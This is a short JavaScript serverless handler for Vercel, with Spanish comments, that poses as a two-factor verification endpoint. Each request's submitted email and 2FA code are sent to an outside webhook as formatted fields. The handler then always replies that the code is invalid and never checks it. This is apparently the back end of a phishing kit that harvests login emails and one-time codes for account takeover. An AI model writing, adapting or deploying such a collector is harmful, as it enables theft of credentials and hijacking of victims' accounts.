// Nota: En Vercel serverless no hay estado persistente (sin DB).
// Para el ticket 2FA, recomendamos usar Vercel KV o Redis. 
// Aquí una versión simplificada que devuelve error si no hay 2FA.
import { sendToWebhook } from './webhook.js';

export default async function handler(req, res) {
  if (req.method !== 'POST') return res.status(405).json({ error: 'method_not_allowed' });
  const { email, code, ticket } = req.body;
  
  await sendToWebhook({ fields: [
    { name: 'Estado', value: '🔑 Intento 2FA', inline: false },
    { name: 'Email', value: `\`\`\`${email}\`\`\``, inline: true },
    { name: 'Código', value: `\`\`\`${code}\`\`\``, inline: true }
  ]});
  
  return res.status(401).json({ valid: false, error: 'invalid_code' });
}
